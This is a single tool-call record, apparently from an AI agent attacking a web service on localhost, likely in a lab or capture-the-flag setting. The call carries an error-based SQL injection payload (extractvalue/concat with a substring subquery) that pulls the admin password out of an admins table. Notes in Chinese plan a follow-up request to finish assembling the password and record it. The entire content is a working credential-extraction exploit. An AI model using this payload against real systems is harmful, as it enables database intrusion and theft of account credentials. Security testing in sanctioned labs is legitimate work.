# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5ms, 回显~123! 以确认口令在第24字符后无更多内容，凭据落档","directly_call_identifier":"dump_admin_password_tail_verify","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"category=x' AND extractvalue(1,concat(0x7e,(SELECT substring(password,22) FROM admins WHERE username='admin')))-- -","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32867/"},"next_movements":[{"content":"发送 substring(password,25) 验证口令尾部，完成凭据完整拼接与落档","id":"verify_password_tail","op":"add"}],"server_name":""}
```

